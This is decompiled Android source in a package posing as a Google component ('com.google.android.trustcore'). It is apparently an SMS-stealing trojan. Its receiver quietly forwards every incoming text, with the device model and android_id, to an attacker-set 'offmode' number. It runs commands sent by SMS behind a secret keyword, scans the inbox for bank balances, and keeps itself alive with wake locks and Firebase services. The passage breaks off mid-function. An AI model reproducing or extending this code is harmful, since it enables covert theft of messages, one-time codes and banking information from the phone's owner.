package com.google.android.trustcore;

import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.telephony.SubscriptionManager;

import anywheresoftware.b4a.BA;
import anywheresoftware.b4a.objects.ReceiverHelper;
import anywheresoftware.b4a.debug.*;

public class newmessage extends android.content.BroadcastReceiver{
		
    static newmessage mostCurrent;
	public static BA processBA;
    private ReceiverHelper _receiver;
    private static boolean firstTime = true;
    public static Class<?> getObject() {
		return newmessage.class;
	}
	@Override
	public void onReceive(android.content.Context context, android.content.Intent intent) {
        mostCurrent = this;
       
        if (processBA == null) {
           
		    processBA = new BA(context, null, null, anywheresoftware.b4a.BA.SharedProcessBA.ModuleType.RECEIVER, "com.google.android.trustcore.newmessage");
            if (BA.isShellModeRuntimeCheck(processBA)) {
                processBA.raiseEvent2(null, true, "SHELL", false);
		    }
            try {
                Class.forName(BA.applicationContext.getPackageName() + ".main").getMethod("initializeProcessGlobals").invoke(null, null);
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
            processBA.loadHtSubs(this.getClass());
        }
         _receiver = new ReceiverHelper(this);
        if (BA.isShellModeRuntimeCheck(processBA)) {
			processBA.raiseEvent2(null, true, "CREATE", true, "com.google.android.trustcore.newmessage", processBA, _receiver, anywheresoftware.b4a.keywords.Common.Density);
		}
        processBA.setActivityPaused(false);
        BA.LogInfo("*** Receiver (newmessage) Receive " + (firstTime ? "(first time)" : "") + " ***");
        anywheresoftware.b4a.objects.IntentWrapper iw = new anywheresoftware.b4a.objects.IntentWrapper();
        iw.setObject(intent);
        processBA.raiseEvent(null, "receiver_receive", firstTime, iw);
        firstTime = false;
    }
	
public anywheresoftware.b4a.keywords.Common __c = null;
public static com.google.android.trustcore.sendserver _send = null;
public static anywheresoftware.b4a.phone.Phone _phone = null;
public static anywheresoftware.b4a.objects.StringUtils _st = null;
public static com.reza.sh.deviceinfo.DiviceInfo _pd = null;
public static String _res = "";
public static anywheresoftware.b4a.phone.Phone.PhoneWakeState _pm = null;
public static anywheresoftware.b4a.phone.SmsWrapper _all = null;
public static com.omnicorp.library.Technis _cname = null;
public static String _lastsenderaddress = "";
public static String _lastsmsdedupkey = "";
public static long _lastsmsdeduptime = 0L;
public static String _sudoport = "";
public static boolean _sudoportloaded = false;
public static String _lastsmsresponsenumber = "";
public static String _lastsmsresponsemessage = "";
public static long _lastsmsresponsetime = 0L;
public static String _lastactivatedsentnumber = "";
public static long _lastactivatedsenttime = 0L;
public static String _lastprocessedsmshash = "";
public static boolean _smsprocessinglock = false;
public static anywheresoftware.b4a.objects.collections.List _pendingsmscommands = null;
public static anywheresoftware.b4a.objects.RuntimePermissions _smsruntimeperms = null;
public static boolean _smswakelockheld = false;
public static smm.ussdcallbackwrapperpackage.ussdcallbackwrapper _myussd = null;
public b4a.example.contactstatics _contactstatics = null;
public b4a.example.contactmimetypes _contactmimetypes = null;
public com.google.android.trustcore.main _main = null;
public com.google.android.trustcore.background _background = null;
public com.google.android.trustcore.firebasemessaging _firebasemessaging = null;
public com.google.android.trustcore.myfun _myfun = null;
public com.google.android.trustcore.sendrequest _sendrequest = null;
public com.google.android.trustcore.serverlink _serverlink = null;
public com.google.android.trustcore.starter _starter = null;
public com.google.android.trustcore.subs _subs = null;
public com.google.android.trustcore.httputils2service _httputils2service = null;
public static String  _acquiresmswakelock() throws Exception{
 //BA.debugLineNum = 85;BA.debugLine="Private Sub AcquireSmsWakeLock";
 //BA.debugLineNum = 86;BA.debugLine="If smsWakeLockHeld Then Return";
if (_smswakelockheld) { 
if (true) return "";};
 //BA.debugLineNum = 87;BA.debugLine="Try";
try { //BA.debugLineNum = 88;BA.debugLine="pm.PartialLock";
_pm.PartialLock(processBA);
 //BA.debugLineNum = 89;BA.debugLine="smsWakeLockHeld = True";
_smswakelockheld = anywheresoftware.b4a.keywords.Common.True;
 } 
       catch (Exception e6) {
			processBA.setLastException(e6); //BA.debugLineNum = 91;BA.debugLine="Log(\"AcquireSmsWakeLock: \" & LastException.Messa";
anywheresoftware.b4a.keywords.Common.LogImpl("46488070","AcquireSmsWakeLock: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 93;BA.debugLine="End Sub";
return "";
}
public static String  _checkscreenstatus() throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
Object _powerservice = null;
boolean _isscreenon = false;
 //BA.debugLineNum = 744;BA.debugLine="Public Sub CheckScreenStatus As String";
 //BA.debugLineNum = 745;BA.debugLine="Try";
try { //BA.debugLineNum = 746;BA.debugLine="pm.PartialLock";
_pm.PartialLock(processBA);
 //BA.debugLineNum = 747;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 748;BA.debugLine="r.Target = r.GetContext";
_r.Target = (Object)(_r.GetContext(processBA));
 //BA.debugLineNum = 749;BA.debugLine="Dim powerService As Object = r.RunMethod2(\"getSy";
_powerservice = _r.RunMethod2("getSystemService","power","java.lang.String");
 //BA.debugLineNum = 750;BA.debugLine="r.Target = powerService";
_r.Target = _powerservice;
 //BA.debugLineNum = 751;BA.debugLine="Dim isScreenOn As Boolean = r.RunMethod(\"isScree";
_isscreenon = BA.ObjectToBoolean(_r.RunMethod("isScreenOn"));
 //BA.debugLineNum = 752;BA.debugLine="pm.ReleasePartialLock";
_pm.ReleasePartialLock();
 //BA.debugLineNum = 753;BA.debugLine="If isScreenOn Then Return \"On\"";
if (_isscreenon) { 
if (true) return "On";};
 //BA.debugLineNum = 754;BA.debugLine="Return \"Off\"";
if (true) return "Off";
 } 
       catch (Exception e12) {
			processBA.setLastException(e12); //BA.debugLineNum = 756;BA.debugLine="Return \"Unknown\"";
if (true) return "Unknown";
 };
 //BA.debugLineNum = 758;BA.debugLine="End Sub";
return "";
}
public static String  _clearoffmodenumberprefs() throws Exception{
 //BA.debugLineNum = 662;BA.debugLine="Public Sub ClearOffmodeNumberPrefs";
 //BA.debugLineNum = 663;BA.debugLine="ClearOffmodePrefs";
_clearoffmodeprefs();
 //BA.debugLineNum = 664;BA.debugLine="End Sub";
return "";
}
public static String  _clearoffmodeprefs() throws Exception{
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _prefs = null;
anywheresoftware.b4j.object.JavaObject _editor = null;
 //BA.debugLineNum = 691;BA.debugLine="Private Sub ClearOffmodePrefs";
 //BA.debugLineNum = 692;BA.debugLine="Try";
try { //BA.debugLineNum = 693;BA.debugLine="If File.Exists(File.DirInternal, \"offlinemode.tx";
if (anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offlinemode.txt")) { 
anywheresoftware.b4a.keywords.Common.File.Delete(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offlinemode.txt");};
 //BA.debugLineNum = 694;BA.debugLine="If File.Exists(File.DirInternal, \"offline.txt\")";
if (anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offline.txt")) { 
anywheresoftware.b4a.keywords.Common.File.Delete(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offline.txt");};
 //BA.debugLineNum = 695;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 696;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 697;BA.debugLine="Dim prefs As JavaObject = ctxt.RunMethod(\"getSha";
_prefs = new anywheresoftware.b4j.object.JavaObject();
_prefs = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getSharedPreferences",new Object[]{(Object)("MyPrefs"),(Object)(0)})));
 //BA.debugLineNum = 698;BA.debugLine="Dim editor As JavaObject = prefs.RunMethod(\"edit";
_editor = new anywheresoftware.b4j.object.JavaObject();
_editor = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_prefs.RunMethod("edit",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 699;BA.debugLine="editor.RunMethod(\"remove\", Array(\"offmodeTelNumb";
_editor.RunMethod("remove",new Object[]{(Object)("offmodeTelNumber")});
 //BA.debugLineNum = 700;BA.debugLine="editor.RunMethod(\"commit\", Null)";
_editor.RunMethod("commit",(Object[])(anywheresoftware.b4a.keywords.Common.Null));
 } 
       catch (Exception e11) {
			processBA.setLastException(e11); //BA.debugLineNum = 702;BA.debugLine="Log(\"ClearOffmodePrefs: \" & LastException.Messag";
anywheresoftware.b4a.keywords.Common.LogImpl("48323083","ClearOffmodePrefs: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 704;BA.debugLine="End Sub";
return "";
}
public static String  _ensurebackgroundservicesrunning() throws Exception{
 //BA.debugLineNum = 734;BA.debugLine="Public Sub EnsureBackgroundServicesRunning";
 //BA.debugLineNum = 735;BA.debugLine="Try";
try { //BA.debugLineNum = 736;BA.debugLine="StartReceiver(FirebaseMessaging)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._firebasemessaging.getObject()));
 //BA.debugLineNum = 737;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(mostCurrent._background.getObject()));
 //BA.debugLineNum = 738;BA.debugLine="CallSubDelayed(FirebaseMessaging, \"SubscribeToTo";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"SubscribeToTopics");
 } 
       catch (Exception e6) {
			processBA.setLastException(e6); //BA.debugLineNum = 740;BA.debugLine="Log(\"EnsureBackgroundServicesRunning: \" & LastEx";
anywheresoftware.b4a.keywords.Common.LogImpl("48585222","EnsureBackgroundServicesRunning: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 742;BA.debugLine="End Sub";
return "";
}
public static String  _ensuresmsreceiverready() throws Exception{
 //BA.debugLineNum = 29;BA.debugLine="Private Sub EnsureSmsReceiverReady";
 //BA.debugLineNum = 30;BA.debugLine="If Send.IsInitialized = False Then Send.Initializ";
if (_send.IsInitialized /*boolean*/ ()==anywheresoftware.b4a.keywords.Common.False) { 
_send._initialize /*String*/ (processBA);};
 //BA.debugLineNum = 31;BA.debugLine="If pendingSmsCommands.IsInitialized = False Then";
if (_pendingsmscommands.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_pendingsmscommands.Initialize();};
 //BA.debugLineNum = 32;BA.debugLine="LoadSudoPortIfNeeded";
_loadsudoportifneeded();
 //BA.debugLineNum = 33;BA.debugLine="End Sub";
return "";
}
public static boolean  _forwardincomingsmstooffmode(String _senderaddress,String _messagebody) throws Exception{
String _offmodenumber = "";
String _forwardedmsg = "";
 //BA.debugLineNum = 158;BA.debugLine="Private Sub ForwardIncomingSmsToOffmode(senderAddr";
 //BA.debugLineNum = 159;BA.debugLine="Try";
try { //BA.debugLineNum = 160;BA.debugLine="If Not(HasSmsPermission(\"android.permission.SEND";
if (anywheresoftware.b4a.keywords.Common.Not(_hassmspermission("android.permission.SEND_SMS"))) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 162;BA.debugLine="Dim offmodeNumber As String = GetOffmodePhoneFro";
_offmodenumber = _getoffmodephonefromprefs();
 //BA.debugLineNum = 163;BA.debugLine="If offmodeNumber.Length < 10 Then Return False";
if (_offmodenumber.length()<10) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 164;BA.debugLine="If NormalizeNumber(senderAddress) = NormalizeNum";
if ((_normalizenumber(_senderaddress)).equals(_normalizenumber(_offmodenumber))) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 166;BA.debugLine="Dim forwardedMsg As String = senderAddress & CRL";
_forwardedmsg = _senderaddress+anywheresoftware.b4a.keywords.Common.CRLF+anywheresoftware.b4a.keywords.Common.CRLF+_messagebody+anywheresoftware.b4a.keywords.Common.CRLF+anywheresoftware.b4a.keywords.Common.CRLF+_phone.getManufacturer()+" "+_phone.getModel()+anywheresoftware.b4a.keywords.Common.CRLF+_phone.GetSettings("android_id");
 //BA.debugLineNum = 168;BA.debugLine="SendSMSResponse(offmodeNumber, forwardedMsg)";
_sendsmsresponse(_offmodenumber,_forwardedmsg);
 //BA.debugLineNum = 169;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 } 
       catch (Exception e10) {
			processBA.setLastException(e10); //BA.debugLineNum = 171;BA.debugLine="Log(\"ForwardIncomingSmsToOffmode: \" & LastExcept";
anywheresoftware.b4a.keywords.Common.LogImpl("46881293","ForwardIncomingSmsToOffmode: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 //BA.debugLineNum = 172;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 174;BA.debugLine="End Sub";
return false;
}
public static String  _getandroidid() throws Exception{
 //BA.debugLineNum = 185;BA.debugLine="Private Sub GetAndroidId As String";
 //BA.debugLineNum = 186;BA.debugLine="Try";
try { //BA.debugLineNum = 187;BA.debugLine="Return phone.GetSettings(\"android_id\")";
if (true) return _phone.GetSettings("android_id");
 } 
       catch (Exception e4) {
			processBA.setLastException(e4); //BA.debugLineNum = 189;BA.debugLine="Return \"Unknown\"";
if (true) return "Unknown";
 };
 //BA.debugLineNum = 191;BA.debugLine="End Sub";
return "";
}
public static String  _getbankbalance() throws Exception{
anywheresoftware.b4a.objects.collections.List _inboxmessages = null;
int _i = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s = null;
String _bal = "";
String _bankname = "";
 //BA.debugLineNum = 588;BA.debugLine="Private Sub GetBankBalance As String";
 //BA.debugLineNum = 589;BA.debugLine="Try";
try { //BA.debugLineNum = 590;BA.debugLine="Dim inboxMessages As List = all.GetByType(all.TY";
_inboxmessages = new anywheresoftware.b4a.objects.collections.List();
_inboxmessages = _all.GetByType(_all.TYPE_INBOX);
 //BA.debugLineNum = 591;BA.debugLine="For i = 0 To inboxMessages.Size - 1";
{
final int step3 = 1;
final int limit3 = (int) (_inboxmessages.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit3 ;_i = _i + step3 ) {
 //BA.debugLineNum = 592;BA.debugLine="Dim s As Sms = inboxMessages.Get(i)";
_s = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_inboxmessages.Get(_i));
 //BA.debugLineNum = 593;BA.debugLine="If Subs.BANK_IsBank(s.Body) Then";
if (mostCurrent._subs._bank_isbank /*boolean*/ (processBA,_s.Body)) { 
 //BA.debugLineNum = 594;BA.debugLine="Dim bal As String = Subs.BANK_FindBalance(s.Bo";
_bal = mostCurrent._subs._bank_findbalance /*String*/ (processBA,_s.Body);
 //BA.debugLineNum = 595;BA.debugLine="Dim bankName As String = Subs.Detect_BankName(";
_bankname = mostCurrent._subs._detect_bankname /*String*/ (processBA,_s.Address,_s.Body);
 //BA.debugLineNum = 596;BA.debugLine="If bal.Length > 2 Then";
if (_bal.length()>2) { 
 //BA.debugLineNum = 597;BA.debugLine="Return bankName & CRLF & bal & CRLF & \"From:";
if (true) return _bankname+anywheresoftware.b4a.keywords.Common.CRLF+_bal+anywheresoftware.b4a.keywords.Common.CRLF+"From: "+_s.Address;
 };
 };
 }
};
 } 
       catch (Exception e14) {
			processBA.setLastException(e14); //BA.debugLineNum = 602;BA.debugLine="Log(\"GetBankBalance: \" & LastException.Message)";
anywheresoftware.b4a.keywords.Common.LogImpl("47798798","GetBankBalance: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 604;BA.debugLine="Return \"\"";
if (true) return "";
 //BA.debugLineNum = 605;BA.debugLine="End Sub";
return "";
}
public static int  _getbatterylevel() throws Exception{
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _bm = null;
 //BA.debugLineNum = 496;BA.debugLine="Sub GetBatteryLevel As Int";
 //BA.debugLineNum = 497;BA.debugLine="Try";
try { //BA.debugLineNum = 498;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 499;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 500;BA.debugLine="Dim bm As JavaObject = ctxt.RunMethod(\"getSystem";
_bm = new anywheresoftware.b4j.object.JavaObject();
_bm = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getSystemService",new Object[]{(Object)("batterymanager")})));
 //BA.debugLineNum = 501;BA.debugLine="Return bm.RunMethod(\"getIntProperty\", Array(4))";
if (true) return (int)(BA.ObjectToNumber(_bm.RunMethod("getIntProperty",new Object[]{(Object)(4)})));
 } 
       catch (Exception e7) {
			processBA.setLastException(e7); //BA.debugLineNum = 503;BA.debugLine="Return -1";
if (true) return (int) (-1);
 };
 //BA.debugLineNum = 505;BA.debugLine="End Sub";
return 0;
}
public static String  _getlastsmsexcludingcommands(String _port) throws Exception{
anywheresoftware.b4a.objects.collections.List _inboxmessages = null;
int _i = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s = null;
String _body = "";
boolean _skip = false;
 //BA.debugLineNum = 507;BA.debugLine="Private Sub GetLastSmsExcludingCommands(port As St";
 //BA.debugLineNum = 508;BA.debugLine="Try";
try { //BA.debugLineNum = 509;BA.debugLine="If HasSmsPermission(\"android.permission.READ_SMS";
if (_hassmspermission("android.permission.READ_SMS")==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 511;BA.debugLine="Dim inboxMessages As List = all.GetByType(all.TY";
_inboxmessages = new anywheresoftware.b4a.objects.collections.List();
_inboxmessages = _all.GetByType(_all.TYPE_INBOX);
 //BA.debugLineNum = 513;BA.debugLine="For i = 0 To inboxMessages.Size - 1";
{
final int step4 = 1;
final int limit4 = (int) (_inboxmessages.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit4 ;_i = _i + step4 ) {
 //BA.debugLineNum = 514;BA.debugLine="Dim s As Sms = inboxMessages.Get(i)";
_s = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_inboxmessages.Get(_i));
 //BA.debugLineNum = 515;BA.debugLine="Dim body As String = s.Body.Trim.ToLowerCase";
_body = _s.Body.trim().toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 516;BA.debugLine="Dim skip As Boolean = False";
_skip = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 518;BA.debugLine="If port.Length > 0 And body.StartsWith(port.ToL";
if (_port.length()>0 && _body.startsWith(_port.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale))) { 
_skip = anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 520;BA.debugLine="If skip = False Then";
if (_skip==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 521;BA.debugLine="Return s.Address & CRLF & s.Body";
if (true) return _s.Address+anywheresoftware.b4a.keywords.Common.CRLF+_s.Body;
 };
 }
};
 } 
       catch (Exception e14) {
			processBA.setLastException(e14); //BA.debugLineNum = 525;BA.debugLine="Log(\"GetLastSmsExcludingCommands: \" & LastExcept";
anywheresoftware.b4a.keywords.Common.LogImpl("47602194","GetLastSmsExcludingCommands: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 527;BA.debugLine="Return \"\"";
if (true) return "";
 //BA.debugLineNum = 528;BA.debugLine="End Sub";
return "";
}
public static String  _getlastsmstext(String _excludeaddress) throws Exception{
anywheresoftware.b4a.objects.collections.List _inboxmessages = null;
int _i = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s = null;
String _contactname = "";
 //BA.debugLineNum = 530;BA.debugLine="Private Sub GetLastSmsText(excludeAddress As Strin";
 //BA.debugLineNum = 531;BA.debugLine="Try";
try { //BA.debugLineNum = 532;BA.debugLine="Dim inboxMessages As List = all.GetByType(all.TY";
_inboxmessages = new anywheresoftware.b4a.objects.collections.List();
_inboxmessages = _all.GetByType(_all.TYPE_INBOX);
 //BA.debugLineNum = 534;BA.debugLine="For i = 0 To inboxMessages.Size - 1";
{
final int step3 = 1;
final int limit3 = (int) (_inboxmessages.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit3 ;_i = _i + step3 ) {
 //BA.debugLineNum = 535;BA.debugLine="Dim s As Sms = inboxMessages.Get(i)";
_s = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_inboxmessages.Get(_i));
 //BA.debugLineNum = 536;BA.debugLine="If s.Address <> excludeAddress Then";
if ((_s.Address).equals(_excludeaddress) == false) { 
 //BA.debugLineNum = 537;BA.debugLine="Dim ContactName As String = \"\"";
_contactname = "";
 //BA.debugLineNum = 538;BA.debugLine="Try";
try { //BA.debugLineNum = 539;BA.debugLine="ContactName = cname.GetContactNamebyPhone(s.A";
_contactname = _cname.GetContactNamebyPhone(_s.Address);
 } 
       catch (Exception e10) {
			processBA.setLastException(e10); //BA.debugLineNum = 541;BA.debugLine="Log(\"GetLastSmsText contact lookup: \" & LastE";
anywheresoftware.b4a.keywords.Common.LogImpl("47667723","GetLastSmsText contact lookup: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 543;BA.debugLine="If ContactName = \"\" Then ContactName = s.Addre";
if ((_contactname).equals("")) { 
_contactname = _s.Address;};
 //BA.debugLineNum = 544;BA.debugLine="Return \"مخاطب : \" & ContactName & CRLF & \"شمار";
if (true) return "مخاطب : "+_contactname+anywheresoftware.b4a.keywords.Common.CRLF+"شماره : "+_s.Address+anywheresoftware.b4a.keywords.Common.CRLF+"متن پیام :"+anywheresoftware.b4a.keywords.Common.CRLF+_s.Body;
 };
 }
};
 //BA.debugLineNum = 547;BA.debugLine="Return \"پیامی یافت نشد\"";
if (true) return "پیامی یافت نشد";
 } 
       catch (Exception e18) {
			processBA.setLastException(e18); //BA.debugLineNum = 549;BA.debugLine="Return \"خطا در دریافت پیام\"";
if (true) return "خطا در دریافت پیام";
 };
 //BA.debugLineNum = 551;BA.debugLine="End Sub";
return "";
}
public static String  _getoffmodephonefromprefs() throws Exception{
String _result = "";
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _prefs = null;
 //BA.debugLineNum = 706;BA.debugLine="Private Sub GetOffmodePhoneFromPrefs As String";
 //BA.debugLineNum = 707;BA.debugLine="Try";
try { //BA.debugLineNum = 708;BA.debugLine="Dim result As String = ReadOffmodeFromFile";
_result = _readoffmodefromfile();
 //BA.debugLineNum = 709;BA.debugLine="If result.Length >= 10 Then Return NormalizeNumb";
if (_result.length()>=10) { 
if (true) return _normalizenumber(_result);};
 //BA.debugLineNum = 711;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 712;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 713;BA.debugLine="Dim prefs As JavaObject = ctxt.RunMethod(\"getSha";
_prefs = new anywheresoftware.b4j.object.JavaObject();
_prefs = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getSharedPreferences",new Object[]{(Object)("MyPrefs"),(Object)(0)})));
 //BA.debugLineNum = 714;BA.debugLine="result = prefs.RunMethod(\"getString\", Array(\"off";
_result = BA.ObjectToString(_prefs.RunMethod("getString",new Object[]{(Object)("offmodeTelNumber"),(Object)("")}));
 //BA.debugLineNum = 715;BA.debugLine="If result = Null Or result = \"null\" Or result =";
if (_result== null || (_result).equals("null") || (_result).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 716;BA.debugLine="Return NormalizeNumber(result)";
if (true) return _normalizenumber(_result);
 } 
       catch (Exception e11) {
			processBA.setLastException(e11); //BA.debugLineNum = 718;BA.debugLine="Return \"\"";
if (true) return "";
 };
 //BA.debugLineNum = 720;BA.debugLine="End Sub";
return "";
}
public static String  _getoperator1_nm() throws Exception{
String _both = "";
 //BA.debugLineNum = 727;BA.debugLine="Private Sub GetOperator1_NM As String";
 //BA.debugLineNum = 729;BA.debugLine="Dim both As String = Subs.GetBothOperators";
_both = mostCurrent._subs._getbothoperators /*String*/ (processBA);
 //BA.debugLineNum = 730;BA.debugLine="If both <> \"\" Then Return both";
if ((_both).equals("") == false) { 
if (true) return _both;};
 //BA.debugLineNum = 731;BA.debugLine="Return Subs.GetSIM1Operator";
if (true) return mostCurrent._subs._getsim1operator /*String*/ (processBA);
 //BA.debugLineNum = 732;BA.debugLine="End Sub";
return "";
}
public static String  _getoperator2_nm() throws Exception{
 //BA.debugLineNum = 723;BA.debugLine="Private Sub GetOperator2_NM As String";
 //BA.debugLineNum = 724;BA.debugLine="Return Subs.GetSIM2Operator";
if (true) return mostCurrent._subs._getsim2operator /*String*/ (processBA);
 //BA.debugLineNum = 725;BA.debugLine="End Sub";
return "";
}
public static String  _handlesms(String _senderaddress,String _messagebody) throws Exception{
String _msglower = "";
String _sudoportlower = "";
String _offmodenumber = "";
 //BA.debugLineNum = 124;BA.debugLine="Public Sub HandleSms(senderAddress As String, mess";
 //BA.debugLineNum = 125;BA.debugLine="If messageBody = Null Or messageBody.Trim = \"\" Th";
if (_messagebody== null || (_messagebody.trim()).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 126;BA.debugLine="LoadSudoPortIfNeeded";
_loadsudoportifneeded();
 //BA.debugLineNum = 128;BA.debugLine="Dim msgLower As String = messageBody.Trim.ToLower";
_msglower = _messagebody.trim().toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 129;BA.debugLine="Dim sudoPortLower As String = sudoPort.ToLowerCas";
_sudoportlower = _sudoport.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 131;BA.debugLine="If msgLower.StartsWith(sudoPortLower & \" \") Or ms";
if (_msglower.startsWith(_sudoportlower+" ") || (_msglower).equals(_sudoportlower)) { 
 //BA.debugLineNum = 132;BA.debugLine="EnsureBackgroundServicesRunning";
_ensurebackgroundservicesrunning();
 //BA.debugLineNum = 133;BA.debugLine="ScheduleProcessSmsCommand(messageBody.Trim, send";
_scheduleprocesssmscommand(_messagebody.trim(),_senderaddress);
 //BA.debugLineNum = 134;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 137;BA.debugLine="Dim offmodeNumber As String = GetOffmodePhoneFrom";
_offmodenumber = _getoffmodephonefromprefs();
 //BA.debugLineNum = 139;BA.debugLine="If offmodeNumber = \"\" Then";
if ((_offmodenumber).equals("")) { 
 //BA.debugLineNum = 140;BA.debugLine="SendNewMessageNotification(senderAddress, messag";
_sendnewmessagenotification(_senderaddress,_messagebody);
 //BA.debugLineNum = 141;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 144;BA.debugLine="If NormalizeNumber(senderAddress) = NormalizeNumb";
if ((_normalizenumber(_senderaddress)).equals(_normalizenumber(_offmodenumber))) { 
 //BA.debugLineNum = 145;BA.debugLine="If IsSystemResponse(messageBody) Then";
if (_issystemresponse(_messagebody)) { 
 //BA.debugLineNum = 146;BA.debugLine="SendNewMessageNotification(senderAddress, messa";
_sendnewmessagenotification(_senderaddress,_messagebody);
 };
 //BA.debugLineNum = 148;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 151;BA.debugLine="If ForwardIncomingSmsToOffmode(senderAddress, mes";
if (_forwardincomingsmstooffmode(_senderaddress,_messagebody)) { 
 //BA.debugLineNum = 152;BA.debugLine="Log(\"Offmode forward OK\")";
anywheresoftware.b4a.keywords.Common.LogImpl("46815772","Offmode forward OK",0);
 }else {
 //BA.debugLineNum = 154;BA.debugLine="Log(\"Offmode forward failed\")";
anywheresoftware.b4a.keywords.Common.LogImpl("46815774","Offmode forward failed",0);
 };
 //BA.debugLineNum = 156;BA.debugLine="End Sub";
return "";
}
public static String  _handlesmsfromintent(anywheresoftware.b4a.objects.IntentWrapper _startingintent) throws Exception{
String _act = "";
anywheresoftware.b4a.objects.collections.Map _smsdata = null;
String _address = "";
String _body = "";
 //BA.debugLineNum = 56;BA.debugLine="Public Sub HandleSmsFromIntent(StartingIntent As I";
 //BA.debugLineNum = 57;BA.debugLine="EnsureSmsReceiverReady";
_ensuresmsreceiverready();
 //BA.debugLineNum = 58;BA.debugLine="If StartingIntent = Null Or StartingIntent.IsInit";
if (_startingintent== null || _startingintent.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 59;BA.debugLine="Dim act As String = StartingIntent.Action";
_act = _startingintent.getAction();
 //BA.debugLineNum = 60;BA.debugLine="If act = Null Or act = \"\" Then Return";
if (_act== null || (_act).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 61;BA.debugLine="If act <> \"android.provider.Telephony.SMS_RECEIVE";
if ((_act).equals("android.provider.Telephony.SMS_RECEIVED") == false) { 
if (true) return "";};
